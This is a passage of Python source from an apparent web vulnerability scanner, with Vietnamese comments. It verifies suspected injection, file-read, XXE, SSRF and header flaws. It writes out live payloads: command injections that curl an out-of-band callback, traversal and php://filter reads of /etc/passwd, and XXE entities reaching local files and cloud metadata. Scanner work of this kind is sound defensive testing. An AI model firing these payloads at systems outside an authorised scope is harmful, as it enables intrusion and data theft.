"""Tầng xác minh SQLi và reflected XSS.

Verifier chỉ xử lý finding ``suspected`` và cập nhật verdict cùng bằng chứng.
Mọi HTTP request của các oracle SQLi đi qua ``ScopeGuard``.
"""

from __future__ import annotations

import base64
import logging
import os
import re
import secrets
import threading
import time
from datetime import datetime, timezone
from typing import Callable
from urllib.parse import quote, quote_plus, unquote, urlencode
import html as _html

import httpx

from webproof.evidence_capture import capture as _capture
from webproof.http_client import ScopeGuard
from webproof.models import Finding, InjectionPoint, Session
from webproof.scan_helpers import (body as _body, json_operator_body, marker_beyond_echo,
                                   request_kwargs as _request_kwargs, xxe_body_payload)
from webproof.text_compare import similarity

logger = logging.getLogger("webproof.verifier")

# Khoá NỐI TIẾP mọi probe đo-thời-gian giữa các luồng verify (xem lỗi #61).
# Gốc rễ: 4 luồng quét dùng chung MỘT PHPSESSID, mà PHP khoá file session theo từng
# request. Khi luồng A đo một payload SLEEP(2) thật, luồng B chạy SLEEP(2) trên điểm
# tiêm khác cùng lúc sẽ làm MỌI request của A (kể cả mẫu kẹp vô hại) đứng ~2 giây.
# Hậu quả kép:
#   - FP (#50): trang KHÔNG có SQL (vd /security.php) bị đo thành 'trễ 2s';
#   - FN (#60 sau khi sửa): SQLi THẬT bị loại vì mẫu kẹp đối chứng cũng chậm theo.
# Vòng xác nhận kiểu-kẹp (#50) không phân biệt được 'độ trễ do CHÍNH payload này' với
# 'độ trễ do payload của luồng anh em'. Chỉ cần đảm bảo KHÔNG luồng nào sleep song song
# trong cửa sổ đo: giữ khoá này suốt một lần `_verify_sqli_time`. Chi phí chấp nhận được
# vì time-based chỉ chạy ở full/aggressive và chỉ trên điểm tiêm nghi SQLi.
_TIME_BASED_LOCK = threading.Lock()


def _now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _similarity(left: str, right: str) -> float:
    return similarity(left, right)


def _numeric_seed(benign: str) -> str:
    """Toán hạng trái hợp lệ cho payload SQLi DẠNG SỐ (xem lỗi #60).

    Điểm tiêm dạng số nằm trong truy vấn không có dấu nháy bao quanh
    (``... WHERE id = $x``). Payload ``{benign} AND SLEEP(2)`` chỉ chạy khi
    ``benign`` là một toán hạng trái HỢP LỆ. Nhưng giá trị gốc của tham số thường
    RỖNG trên form (DVWA gửi ``id=``) → ``WHERE id =  AND SLEEP`` là lỗi cú pháp,
    không bao giờ trễ. Giữ giá trị gốc nếu nó là số nguyên; nếu không, thay bằng
    ``1`` — một giá trị gần như luôn khớp một dòng và cho cú pháp đúng."""
    value = (benign or "").strip()
    return value if value.isdigit() else "1"


_SQL_ENGINE_RE = re.compile(r'mysql|mariadb|postgre|sqlite|mssql|sql syntax|sqlstate', re.I)

# Chữ ký TRANG LỖI SQL (khác _SQL_ENGINE_RE vốn gồm cả tên engine có thể xuất hiện
# vô hại). Dùng để loại ca 'nonce nằm trong thông báo lỗi cú pháp' khỏi UNION: đó là
# phản chiếu-trong-lỗi, KHÔNG phải UNION chạy (bWAPP trả HTTP 200 kèm lỗi inline).
_SQL_ERROR_RE = re.compile(
    r'you have an error in your sql|sql syntax|sqlstate|'
    r'unclosed quotation mark|incorrect syntax near|'
    r'quoted string not properly terminated|unterminated quoted string|'
    r'unrecognized token|ora-\d{5}|mysql_fetch|pg_query|sqlite3',
    re.I)

# Dấu hiệu param bị PHP biến thành MẢNG (param[$ne]= → ['$ne'=>'']). Nếu xuất hiện
# thì backend KHÔNG diễn giải $ne như toán tử NoSQL — đó là app PHP/SQL (vd DVWA/MySQL).
_PHP_ARRAY_RE = re.compile(
    r'array to string conversion|expects parameter \d|illegal (?:string )?offset',
    re.I)

# Chữ ký của dịch vụ CHỈ-nội-bộ: nếu xuất hiện trong phản hồi (ngoài chỗ echo probe,
# không có trong baseline, lặp lại ổn định) thì chứng tỏ server ĐÃ thật sự gọi tới
# tài nguyên nội bộ — bằng chứng SSRF không cần OOB. Giữ đồng bộ với scanner._detect_ssrf.
_SSRF_INTERNAL_SIGNATURES = (
    'ami-id', 'instance-id', 'iam/security-credentials', 'computemetadata',
    'redis_version', 'mongodb', 'ssh-2.0', 'root:',
)

# Scheme ĐỌC TÀI NGUYÊN CỤC BỘ: không có request mạng nào xảy ra khi server xử lý chúng.
# Lấy được nội dung file qua các scheme này là Local File Inclusion / Path Traversal,
# KHÔNG phải SSRF — "Server-Side Request Forgery" theo định nghĩa đòi server tự GỬI một
# REQUEST. Dùng để chặn oracle SSRF kết luận trên chính chữ ký nội dung file ('root:').
# 'jar:file:' là cục bộ, nhưng 'jar:http:' vẫn là request mạng nên không nằm đây.
_SSRF_LOCAL_SCHEMES = (
    'file:', 'netdoc:', 'php:', 'phar:', 'zip:', 'rar:', 'ogg:', 'data:',
    'expect:', 'glob:', 'compress.zlib:', 'compress.bzip2:', 'jar:file:',
)


def _content_after_nonce(text: str, nonce: str) -> str:
    """Nội dung mà entity XXE bung ra, ngay sau nonce trong phản hồi.

    Không gắn với thẻ đóng nào: khuôn thật là <login>…</login>, không phải <foo>.
    Lấy đoạn từ sau nonce tới thẻ kế tiếp, bỏ `&xxe;` chưa bung → còn lại là nội
    dung file/resource thật thì mới coi là bằng chứng; rỗng tức entity không bung."""
    after = text[text.index(nonce) + len(nonce):]
    segment = after.split("<", 1)[0]          # tới thẻ đóng kế tiếp (bất kỳ tên gì)
    return segment.replace("&xxe;", "").strip()


def _browser_url(ip: InjectionPoint, value: str) -> str:
    """Tạo URL GET để browser mở, giữ các query parameter còn lại."""
    pairs = list(ip.params.items())
    replaced = False
    output: list[tuple[str, str]] = []
    for key, current in pairs:
        if key == ip.param:
            output.append((key, value))
            replaced = True
        else:
            output.append((key, current))
    if not replaced:
        output.append((ip.param, value))
    return str(httpx.URL(ip.url).copy_with(query=urlencode(output, doseq=True).encode()))


def _default_browser_factory():
    try:
        from selenium import webdriver
        from selenium.webdriver.chrome.options import Options
        from selenium.webdriver.chrome.service import Service
    except ImportError as exc:
        raise RuntimeError("XSS verifier cần cài selenium") from exc

    options = Options()
    options.add_argument("--headless=new")
    options.add_argument("--disable-gpu")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    # Debian chromium không được Selenium Manager tự nhận (nó tìm Google Chrome) → trỏ
    # thẳng binary + driver qua env (CHROME_BIN/CHROMEDRIVER do Dockerfile đặt). Khi chạy
    # ngoài Docker mà có sẵn Google Chrome thì bỏ trống env, Selenium Manager tự lo.
    chrome_bin = os.environ.get("CHROME_BIN")
    if chrome_bin and os.path.exists(chrome_bin):
        options.binary_location = chrome_bin
    driver_path = os.environ.get("CHROMEDRIVER")
    service = Service(driver_path) if driver_path and os.path.exists(driver_path) else None
    return webdriver.Chrome(options=options, service=service)


class Verifier:
    def __init__(
        self,
        guard: ScopeGuard,
        *,
        browser_factory: Callable | None = None,
        max_union_columns: int = 10,
        boolean_repetitions: int = 2,
        session: Session | None = None,
        enable_time_based: bool = False,
        time_delay: float = 2.0,
        time_repetitions: int = 2,
        oob_listener=None,
    ):
        if max_union_columns < 1:
            raise ValueError("max_union_columns phải >= 1")
        if boolean_repetitions < 1:
            raise ValueError("boolean_repetitions phải >= 1")
        if not 0 < time_delay <= 5 or time_repetitions < 1:
            raise ValueError("time_delay phải trong (0, 5] và time_repetitions phải >= 1")
        self.guard = guard
        self.browser_factory = browser_factory or _default_browser_factory
        self.max_union_columns = max_union_columns
        self.boolean_repetitions = boolean_repetitions
        self.session = session
        self.enable_time_based = enable_time_based
        self.time_delay = time_delay
        self.time_repetitions = time_repetitions
        self.oob_listener = oob_listener
        # Response cuối cùng mà oracle gửi đi. Khi oracle kết luận "verified",
        # `verify()` dùng nó làm bằng chứng hiển thị: oracle thường gửi PoC
        # riêng (khác payload lúc dò), nên exchange lúc dò không chứng minh
        # được gì — xem docs/14, mục "bằng chứng vô hình".
        #
        # PHẢI theo từng luồng: engine tạo MỘT Verifier rồi dùng chung cho cả
        # ThreadPoolExecutor. Để ở `self` thì luồng này ghi đè luồng kia và
        # finding bị gắn bằng chứng của finding khác (đo 24/12/2026: ca
        # host-header nhận đúng response UNION SELECT của một điểm chèn khác).
        self._tls = threading.local()

    def _request(self, ip: InjectionPoint, value: str) -> httpx.Response:
        kwargs = _request_kwargs(ip, value)
        if self.session:
            if self.session.cookies:
                kwargs["cookies"] = self.session.cookies
            if self.session.headers:
                # Gộp, KHÔNG ghi đè: điểm chèn thân đã đặt Content-Type, phải giữ.
                kwargs["headers"] = {**self.session.headers, **kwargs.get("headers", {})}
        response = self.guard.request(ip.method, ip.url, **kwargs)
        self._tls.last_response = response
        return response

    def verify(self, finding: Finding, ip: InjectionPoint) -> str:
        """Xác minh finding và trả về ``verified``, ``unconfirmed`` hoặc ``refuted``."""
        if finding.status != "suspected":
            return finding.status
        dispatch = {
            "sqli": self._verify_sqli,
            "xss": self._verify_xss,
            "cmdi": self._verify_cmdi,
            "ssti": self._verify_ssti,
            "path-traversal": self._verify_path_traversal,
            "lfi": self._verify_lfi,
            "xxe": self._verify_xxe,
            "rfi": self._verify_rfi,
            "open-redirect": self._verify_open_redirect,
            "idor": self._verify_idor,
            "ssrf": self._verify_ssrf, "cors": self._verify_cors,
            "crlf": self._verify_crlf, "host-header": self._verify_host_header,
            "jwt": self._verify_jwt, "nosqli": self._verify_nosqli,
            "deserialization": self._verify_deserialization,
            "http-smuggling": self._verify_http_smuggling,
            "websocket": self._verify_websocket,
        }
        handler = dispatch.get(finding.check_id)
        if handler is None:
            if finding.check_id in {"csrf", "session-fixation"}:
                finding.verification = {"method": "detector-only", "oracle": "none"}
                return finding.status
            finding.verification = {"method": "unsupported", "oracle": "none"}
            return "unconfirmed"
        self._tls.last_response = None
        verdict = handler(finding, ip)
        finding.status = verdict
        # Oracle gửi PoC riêng, khác payload lúc dò. Nếu giữ exchange lúc dò,
        # trang chi tiết hiện một request vô hại và người đọc tưởng là FP
        # (vd LFI: lúc dò trả về trang bình thường, chứng minh nằm ở request
        # php://filter sau đó). Thay bằng request/response mà oracle đã dùng
        # để kết luận, nên cURL ở báo cáo cũng tái lập đúng bằng chứng.
        proof_response = getattr(self._tls, "last_response", None)
        if verdict == "verified" and proof_response is not None:
            proof = _capture(proof_response)
            if proof:
                finding.exchange = proof
        self._tls.last_response = None
        return verdict

    def _verify_cmdi(self, finding: Finding, ip: InjectionPoint) -> str:
        nonce = f"WPCMD_{secrets.token_hex(8)}"
        templates = (
            f"| echo {nonce}", f"|| echo {nonce}", f"&& echo {nonce}",
            f"$(echo {nonce})", f"`echo {nonce}`",
        )
        for payload in templates:
            response = self._request(ip, payload)
            body = _body(response)
            # Marker phải là OUTPUT của lệnh, KHÔNG phải input phản chiếu.
            # Nếu "echo {nonce}" (hoặc cả payload) còn trong response → đó là
            # reflection (vd trang XSS), không phải command execution → bỏ qua.
            if nonce in body and f"echo {nonce}" not in body and payload not in body:
                finding.verification = {
                    "method": "echo-marker", "oracle": "unique-marker-in-response",
                    "nonce": nonce, "payload_template": payload,
                }
                finding.evidence = "Command injection: echo marker xuất hiện nguyên vẹn trong response"
                return "verified"
        finding.verification = {"method": "echo-marker", "oracle": "marker-not-found", "nonce": nonce}
        if self.oob_listener:
            token = f"WPOOB_{secrets.token_hex(8)}"
            callback_url = self.oob_listener.generate_callback_url(token)
            for payload in (f"| curl {callback_url}", f"; curl {callback_url}",
                            f"`curl {callback_url}`", f"$(curl {callback_url})"):
                self._request(ip, payload)
            time.sleep(3)
            if self.oob_listener.has_token(token):
                finding.verification = {"oracle": "oob-callback", "token": token}
                return "verified"
        return "unconfirmed"

    def _verify_ssti(self, finding: Finding, ip: InjectionPoint) -> str:
        a = secrets.randbelow(700) + 300
        b = secrets.randbelow(700) + 300
        expected = str(a * b)
        templates = (
            f"{{{{{a}*{b}}}}}", f"${{{a}*{b}}}", f"<%= {a}*{b} %>",
            f"#{{{a}*{b}}}", f"[[${{{a}*{b}}}]]", f"*{{{a}*{b}}}",
        )
        baseline = _body(self._request(ip, ip.params.get(ip.param, "")))
        for template in templates:
            response = self._request(ip, template)
            if expected in _body(response) and expected not in baseline:
                finding.verification = {
                    "method": "unique-computation", "oracle": "computed-result-in-response",
                    "expression": f"{a}*{b}", "expected": expected, "template": template,
                }
                finding.evidence = f"SSTI: expression {a}*{b}={expected} xuất hiện trong response"
                return "verified"
        finding.verification = {"method": "unique-computation", "oracle": "result-not-found", "expected": expected}
        return "unconfirmed"

    def _verify_path_traversal(self, finding: Finding, ip: InjectionPoint) -> str:
        baseline = _body(self._request(ip, ip.params.get(ip.param, ""))).lower()
        targets = [f"{depth}etc/passwd" for depth in ("../", "../../", "../../../", "../../../../", "../../../../../")]
        targets += [f"{depth.replace('/', chr(92))}Windows{chr(92)}win.ini" for depth in ("../", "../../", "../../../")]
        targets += [f"{depth}etc/passwd" for depth in ("..%2f", "..%2f..%2f", "..%2f..%2f..%2f")]
        for payload in targets:
            text = _body(self._request(ip, payload)).lower()
            if re.search(r"root:[x*]:0:0:", text) and not re.search(r"root:[x*]:0:0:", baseline):
                finding.verification = {"method": "known-file-read", "oracle": "file-content-signature", "file": "/etc/passwd", "payload": payload}
                finding.evidence = "Path traversal: đọc được nội dung file hệ thống qua directory traversal"
                return "verified"
            if "[extensions]" in text and "[fonts]" in text and not ("[extensions]" in baseline and "[fonts]" in baseline):
                finding.verification = {"method": "known-file-read", "oracle": "file-content-signature", "file": "C:\\Windows\\win.ini", "payload": payload}
                finding.evidence = "Path traversal: đọc được nội dung win.ini qua directory traversal"
                return "verified"
        finding.verification = {"method": "known-file-read", "oracle": "signature-not-found"}
        return "unconfirmed"

    def _verify_lfi(self, finding: Finding, ip: InjectionPoint) -> str:
        filter_payload = "php://filter/convert.base64-encode/resource=/etc/passwd"
        baseline = _body(self._request(ip, ip.params.get(ip.param, "")))
        response = self._request(ip, filter_payload)
        for candidate in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", _body(response)):
            try:
                decoded = base64.b64decode(candidate, validate=True).decode("utf-8", errors="ignore")
            except (ValueError, base64.binascii.Error):
                continue
            if "root:" in decoded and "root:" not in baseline:
                finding.verification = {"method": "php-filter-base64", "oracle": "decoded-file-content", "file": "/etc/passwd"}
                finding.evidence = "LFI: PHP filter giải mã được nội dung /etc/passwd"
                return "verified"
        for payload in ("../../../etc/passwd", "/etc/passwd"):
            text = _body(self._request(ip, payload))
            if re.search(r"root:[x*]:0:0:", text) and not re.search(r"root:[x*]:0:0:", baseline):
                finding.verification = {"method": "known-file-read", "oracle": "file-content-signature", "file": "/etc/passwd"}
                finding.evidence = "LFI: response chứa nội dung file hệ thống"
                return "verified"
        finding.verification = {"method": "php-filter-then-known-file", "oracle": "signature-not-found"}
        return "unconfirmed"

    def _verify_xxe(self, finding: Finding, ip: InjectionPoint) -> str:
        if ip.method.upper() not in ("POST", "PUT"):
            finding.verification = {"method": "entity-expansion", "oracle": "unsupported-method"}
            return "unconfirmed"

        if ip.is_body_point:
            headers = {"Content-Type": ip.content_type or "application/xml"}
        else:
            headers = {"Content-Type": "application/xml"}
        if self.session and self.session.headers:
            headers.update(self.session.headers)
        cookies = self.session.cookies if self.session else None

        # --- Stage 1: Classic entity expansion (file read) ---
        nonce = f"WPXXE_{secrets.token_hex(8)}"

        def _xxe(system_uri: str, *, with_nonce: bool = True) -> bytes:
            """Payload XXE: chèn vào KHUÔN thật nếu là điểm chèn thân, nếu không
            dùng <foo> chung. with_nonce=False cho OOB (không cần phản chiếu)."""
            prefix = nonce if with_nonce else ""
            if ip.is_body_point:
                return xxe_body_payload(ip.body, system_uri, entity="xxe", prefix=prefix).encode()
            ref = f"{prefix}&xxe;"
            return (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "{system_uri}">]>'
                    f"<foo>{ref}</foo>").encode()

        baseline = _body(self._request(ip, ip.params.get(ip.param, "")))
        for target_file in ("/etc/hostname", "/etc/passwd", "C:/Windows/win.ini", "C:/Windows/system.ini"):
            payload = _xxe(f"file://{target_file}")
            response = self.guard.request(ip.method, ip.url, content=payload,
                                          headers=headers, cookies=cookies)
            text = _body(response)
            if nonce in text and text != baseline:
                if _content_after_nonce(text, nonce):
                    finding.verification = {"method": "entity-expansion", "oracle": "xxe-file-content-after-marker",
                                            "nonce": nonce, "target_file": target_file}
                    finding.evidence = f"XXE: entity expansion đọc được nội dung {target_file}"
                    return "verified"

        # --- Stage 2: SSRF via XXE (internal HTTP resource) ---
        ssrf_targets = [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1:80/",
            "http://[::1]:80/",
        ]
        for ssrf_url in ssrf_targets:
            response = self.guard.request(ip.method, ip.url, content=_xxe(ssrf_url),
                                          headers=headers, cookies=cookies)
            text = _body(response)
            if nonce in text and text != baseline:
                if _content_after_nonce(text, nonce):
                    finding.verification = {"method": "xxe-ssrf", "oracle": "internal-resource-content",
                                            "nonce": nonce, "ssrf_target": ssrf_url}
                    finding.evidence = f"XXE-SSRF: entity expansion truy cập được internal resource {ssrf_url}"
                    return "verified"

        # --- Stage 3: Blind XXE via OOB (general entity) ---
        if self.oob_listener:
            token = f"WPOOB_{secrets.token_hex(8)}"
            callback_url = self.oob_listener.generate_callback_url(token)
            self.guard.request(ip.method, ip.url, content=_xxe(callback_url, with_nonce=False),
                               headers=headers, cookies=cookies)
            time.sleep(3)
            if self.oob_listener.has_token(token):
                finding.verification = {"method": "xxe-blind-oob", "oracle": "oob-callback", "token": token}
                finding.evidence = "Blind XXE: OOB callback xác nhận server parse external entity"
                return "verified"

            # --- Stage 4: Blind XXE via parameter entity + OOB ---
            token2 = f"WPOOB_{secrets.token_hex(8)}"
            callback_url2 = self.oob_listener.generate_callback_url(token2)
            param_entity_payload = (
                f'<?xml version="1.0"?><!DOCTYPE foo ['
                f'<!ENTITY % xxe SYSTEM "{callback_url2}">'
                f'%xxe;]><foo>test</foo>'
            )
            self.guard.request(ip.method, ip.url, content=param_entity_payload.encode(),
                               headers=headers, cookies=cookies)
            time.sleep(3)
            if self.oob_listener.has_token(token2):
                finding.verification = {"method": "xxe-blind-param-entity", "oracle": "oob-callback", "token": token2}
                finding.evidence = "Blind XXE: parameter entity OOB callback xác nhận XXE"
                return "verified"

        finding.verification = {"method": "xxe-chained", "oracle": "no-confirming-signal", "nonce": nonce}
        return "unconfirmed"

    def _verify_rfi(self, finding: Finding, ip: InjectionPoint) -> str:
        """Xác minh bằng data URI ĐÃ MÃ HOÁ base64.

        Không thể dựa vào việc "nonce xuất hiện trong trang": trang lưu-rồi-hiển-thị in lại
        y nguyên dữ liệu đã nhập, và trang không escape HTML còn render `<p>nonce</p>`
        giống hệt kết quả include thật — soi body không phân biệt nổi (đo ngày 24/12/2026
        trên htmli_stored.php, xss_stored_1.php, sqli_7.php).

        Base64 thì phân biệt được: nếu chỉ phản chiếu, trang chứa chuỗi base64 và KHÔNG bao
        giờ chứa nonce dạng chữ; nếu server thực sự nạp data URI, nó giải mã rồi in nonce ra.
        """
        nonce = f"WPRFI_{secrets.token_hex(8)}"
        encoded = base64.b64encode(nonce.encode()).decode()
        for payload in (f"data://text/plain;base64,{encoded}",
                        f"data://text/html;base64,{encoded}"):
            response = self._request(ip, payload)
            # nonce dạng chữ KHÔNG nằm trong payload → thấy nó nghĩa là đã được giải mã.
            if marker_beyond_echo(_body(response), nonce, payload):
                finding.verification = {"method": "data-uri-marker", "oracle": "unique-marker-in-response", "nonce": nonce}
                finding.evidence = "RFI: data URI content included và hiển thị trong response"
                return "verified"
        finding.verification = {"method": "data-uri-marker", "oracle": "marker-not-found", "nonce": nonce}
        return "unconfirmed"

    def _verify_open_redirect(self, finding: Finding, ip: InjectionPoint) -> str:
        marker_domain = f"wptest-{secrets.token_hex(4)}.example.com"
        for payload in (f"https://{marker_domain}/", f"//{marker_domain}/", f"https://{marker_domain}/%2f.."):
            response = self._request(ip, payload)
            location = response.headers.get("location", "")
            # Open redirect THẬT: status 3xx + Location trỏ domain ngoài.
            # Marker xuất hiện trong body chỉ là input phản chiếu (vd trang XSS),
            # KHÔNG phải redirect → không tính.
            if response.status_code in (301, 302, 303, 307, 308) and marker_domain in location:
                finding.verification = {"method": "redirect-check", "oracle": "location-header-contains-marker", "marker_domain": marker_domain, "status_code": response.status_code}
                finding.evidence = f"Open redirect: server redirect (HTTP {response.status_code}) đến external domain {marker_domain}"
                return "verified"
        finding.verification = {"method": "redirect-check", "oracle": "marker-domain-not-found", "marker_domain": marker_domain}
        return "unconfirmed"

    def _verify_idor(self, finding: Finding, ip: InjectionPoint) -> str:
        if self.session is None:
            finding.verification = {"method": "id-swap", "oracle": "session-required"}
            return "unconfirmed"
        original = ip.params.get(ip.param, "")
        baseline = _body(self._request(ip, original))
        for probe in ("1", "0", "99999"):
            if probe == original:
                continue
            first = self._request(ip, probe)
            body = _body(first)
            lowered = body.lower()
            if first.status_code != 200 or any(word in lowered for word in ("error", "not found", "denied")):
                continue
            # Phải KHÁC baseline đáng kể. Nếu gần giống (chỉ khác do input phản
            # chiếu, vd trang XSS) → không phải object khác → bỏ qua, tránh FP.
            if _similarity(body, baseline) >= 0.95:
                continue
            second = self._request(ip, probe)
            lap_lai = _similarity(body, _body(second))
            if second.status_code == 200 and lap_lai >= 0.90:
                # KHÔNG trả "verified": phép thử này KHÔNG chứng minh được lỗi phân quyền.
                #
                # "Đổi id thì ra object khác, hợp lệ, ổn định" chính là hành vi BÌNH THƯỜNG
                # của mọi endpoint tài nguyên (/product?id=1 so với ?id=2). IDOR thật đòi
                # thêm một điều mà MỘT tài khoản không thể chứng minh: object đó thuộc về
                # NGƯỜI KHÁC và phiên hiện tại lẽ ra không được xem. Muốn chứng minh phải
                # có HAI tài khoản: thứ A thấy thì B không được thấy.
                #
                # Đo 27/12 trên bWAPP, cả 5 ca "idor verified" đều sai, và tham số thậm chí
                # không phải mã định danh: `title` là ô tìm kiếm (xss_ajax_1-2.php),
                # `file` là đường dẫn tệp (restrict_folder_access.php), `bug` là ô chọn mức
                # khó (insecure_crypt_storage_2.php, sm_webdav.php). Xem lỗi #57.
                #
                # Trả "suspected" là đúng mô hình của đề tài: bộ dò thấy dấu hiệu, oracle
                # không chứng minh được → giữ nguyên mức nghi ngờ, không nâng cấp.
                finding.verification = {
                    "method": "id-swap",
                    "oracle": "different-object-for-different-id-khong-phai-bang-chung-phan-quyen",
                    "original_id": original,
                    "swapped_id": probe,
                    # Trước đây trường "similarity" lưu NHẦM: nó là độ giống giữa HAI lần
                    # gửi cùng probe (tức độ lặp lại), nên luôn bằng 1.0 và khiến bằng
                    # chứng đọc như thể "giống hệt baseline". Tách hẳn hai con số.
                    "similarity_vs_baseline": _similarity(body, baseline),
                    "repeatability": lap_lai,
                    "can_hai_tai_khoan": True,
                }
                finding.evidence = (
                    f"Đổi {ip.param}='{original}' thành '{probe}' trả về nội dung khác và "
                    f"ổn định — mới là DẤU HIỆU, chưa phải bằng chứng IDOR: cần hai tài "
                    f"khoản để chứng minh object thuộc về người khác"
                )
                return "suspected"
        finding.verification = {"method": "id-swap", "oracle": "no-stable-different-object"}
        return "unconfirmed"

    def _verify_ssrf(self, finding: Finding, ip: InjectionPoint) -> str:
        # 1) OOB callback: bằng chứng mạnh nhất — server THẬT SỰ gọi ra ngoài tới ta.
        if self.oob_listener:
            token = f"WPOOB_{secrets.token_hex(8)}"; callback = self.oob_listener.generate_callback_url(token)
            self._request(ip, callback); time.sleep(3)
            if self.oob_listener.has_token(token):
                finding.verification = {"oracle": "oob-callback", "token": token}; return "verified"
        # 2) Tái lập chữ ký dịch vụ nội bộ. KHÔNG dùng oracle "status >= 500" nữa: mọi app
        #    đều có thể trả 500 khi gặp input lạ → đó KHÔNG phải bằng chứng SSRF (lần quét
        #    25/12 Juice Shop có 11 ca chỉ dựa vào 500). Chỉ coi là verified khi probe làm
        #    lộ chữ ký của dịch vụ chỉ-nội-bộ, NGOÀI chỗ echo probe, KHÔNG có trong baseline,
        #    và LẶP LẠI ổn định (loại trang lỗi/echo ngẫu nhiên).
        probe = finding.payload or "http://169.254.169.254/latest/meta-data/"
        probe_l = probe.lower()
        # Probe dùng scheme đọc tài nguyên CỤC BỘ không chứng minh được SSRF: server không
        # gửi request nào cả. Đọc được /etc/passwd qua 'file:///etc/passwd' là LFI/Path
        # Traversal, và oracle lfi + path-traversal đã xác minh ĐÚNG NHÃN trên CHÍNH param
        # đó rồi; kết luận verified ở đây chỉ đẻ thêm một bản sao sai nhãn.
        # (bWAPP 27/12: directory_traversal_1.php?page và rlfi.php?language — cả hai ra
        #  'ssrf verified' với chữ ký 'root:' trong khi payload là file:///etc/passwd.)
        if probe_l.startswith(_SSRF_LOCAL_SCHEMES):
            finding.verification = {"oracle": "local-scheme-not-a-network-request",
                                    "probe_scheme": probe_l.split(":", 1)[0] + ":"}
            return "unconfirmed"
        baseline = _body(self._request(ip, "wp-ssrf-baseline")).lower()
        # Chữ ký NẰM TRONG chính payload (ví dụ 'instance-id' trong URL
        # .../meta-data/instance-id) KHÔNG bao giờ chứng minh được server fetch metadata:
        # server chỉ cần phản chiếu lại URL là trúng (bWAPP 3 FP redirect 27/12). Loại mọi
        # chữ ký là chuỗi con của payload (đã giải mã 2 lớp), chỉ giữ chữ ký đến từ NỘI DUNG
        # dịch vụ nội bộ thật (root:, redis_version, ssh-2.0, mongodb...).
        probe_decoded = unquote(unquote(probe_l))
        usable_sigs = [s for s in _SSRF_INTERNAL_SIGNATURES
                       if s not in probe_l and s not in probe_decoded]

        def _hit() -> str | None:
            text = _body(self._request(ip, probe)).lower()
            return next((sig for sig in usable_sigs
                         if sig in text and sig not in baseline
                         and marker_beyond_echo(text, sig, probe_l)), None)

        first = _hit()
        if first and _hit() == first:
            finding.verification = {"oracle": "internal-signature-reproduced", "signature": first}
            return "verified"
        return "unconfirmed"

    def _verify_cors(self, finding: Finding, ip: InjectionPoint) -> str:
        evil = "http://proof-of-concept.evil.example"
        headers = {"Origin": evil}; headers.update(self.session.headers if self.session else {})
        response = self.guard.request(ip.method, ip.url, headers=headers, cookies=self.session.cookies if self.session else None)
        acao = response.headers.get("access-control-allow-origin", "")
        acac = response.headers.get("access-control-allow-credentials", "").strip().lower() == "true"
        # PHẢN CHIẾU Origin tùy ý: máy chủ dội lại đúng Origin độc ta gửi — nguy hiểm,
        # nhất là khi kèm Allow-Credentials (đọc được dữ liệu có phiên của nạn nhân).
        if acao == evil:
            finding.verification = {"oracle": "origin-reflection", "acao": acao, "allow_credentials": acac}
            if acac:
                finding.evidence = "CORS: máy chủ phản chiếu Origin tùy ý kèm Allow-Credentials true"
            else:
                finding.evidence = "CORS: máy chủ phản chiếu Origin tùy ý"
            return "verified"
        # WILDCARD '*' KHÁC phản chiếu: không dội theo Origin, và '*' + credentials bị
        # TRÌNH DUYỆT CHẶN hẳn, nên không đọc được dữ liệu có phiên của ai cả.
        #
        # Vì vậy trả 'observed' chứ KHÔNG phải 'verified': ta mới quan sát được một
        # cấu hình, chưa chứng minh khai thác được gì — mà trong đề tài này 'verified'
        # có nghĩa hẹp là "đã chứng minh, có PoC". Bản cũ trả 'verified' tự mâu thuẫn
        # với chính chú thích của nó ("tác động thường thấp"), và hậu quả đo được:
        # toàn bộ 6/6 phát hiện 'verified' của Juice Shop đều chỉ là header '*' trên
        # một API công khai — đọc báo cáo sẽ tưởng tìm ra 6 lỗ hổng đã chứng minh.
        # Xem lỗi #56. (Gán đúng NHÃN oracle đã sửa ở #41; đây là sửa VERDICT.)
        if acao == "*":
            finding.verification = {"oracle": "wildcard-acao", "acao": "*", "allow_credentials": acac}
            finding.evidence = (
                "CORS: Access-Control-Allow-Origin = * (wildcard, không phải phản chiếu "
                "Origin; trình duyệt chặn '*' kèm credentials nên chưa chứng minh đọc "
                "được dữ liệu có phiên)"
            )
            return "observed"
        return "unconfirmed"

    def _verify_crlf(self, finding: Finding, ip: InjectionPoint) -> str:
        marker = f"X-WP-{secrets.token_hex(6)}"
        response = self._request(ip, f"%0d%0a{marker}:verified")
        # CRLF splitting THẬT tạo một HEADER MỚI tên = marker. Oracle cũ kiểm
        # `marker in str(response.headers)` → khớp cả khi marker chỉ là CHUỖI CON trong
        # GIÁ TRỊ một header (server phản chiếu value, KHÔNG tách header) → verified sai
        # mà header lưu không có marker (ca xss_stored_2.php `genre`). Phải là TÊN header.
        if marker.lower() in {name.lower() for name in response.headers.keys()}:
            finding.verification = {"oracle": "header-injection", "marker": marker}; return "verified"
        return "unconfirmed"

    def _verify_host_header(self, finding: Finding, ip: InjectionPoint) -> str:
        """Host header injection: marker phải nằm trong một URL thì mới là bằng chứng.

        Bản cũ chấp nhận marker xuất hiện **bất kỳ đâu trong body** — đúng cái bẫy
        "marker chỉ là chuỗi con" mà dự án đã phải sửa cho CRLF (#đòi marker là TÊN
        header) và SSRF (#đòi chữ ký nằm ngoài chỗ echo). In ra `Host: <marker>` trong
        một trang chẩn đoán thì không khai thác được gì.

        Khai thác được là khi máy chủ **dựng URL** từ Host ta gửi: link tuyệt đối trong
        trang (đầu độc cache, đầu độc link đặt lại mật khẩu) hoặc `Location` của
        redirect. Nên oracle đòi marker nằm trong ngữ cảnh URL, và **lưu lại đoạn văn
        bản quanh nó** làm bằng chứng — phát hiện host-header `verified` ngày 27/12 có
        `response_body` rỗng, tức không có gì để người đọc kiểm. Xem lỗi #58.
        """
        marker = f"wp-verify-{secrets.token_hex(6)}.example"
        phan_chieu_tho: dict | None = None
        for name in ("X-Forwarded-Host", "Host"):
            headers = {name: marker}; headers.update(self.session.headers if self.session else {})
            response = self.guard.request(ip.method, ip.url, headers=headers, cookies=self.session.cookies if self.session else None)
            location = response.headers.get("location", "")
            if marker in location:
                finding.verification = {"oracle": "host-reflection", "header": name,
                                        "where": "location", "snippet": location[:200]}
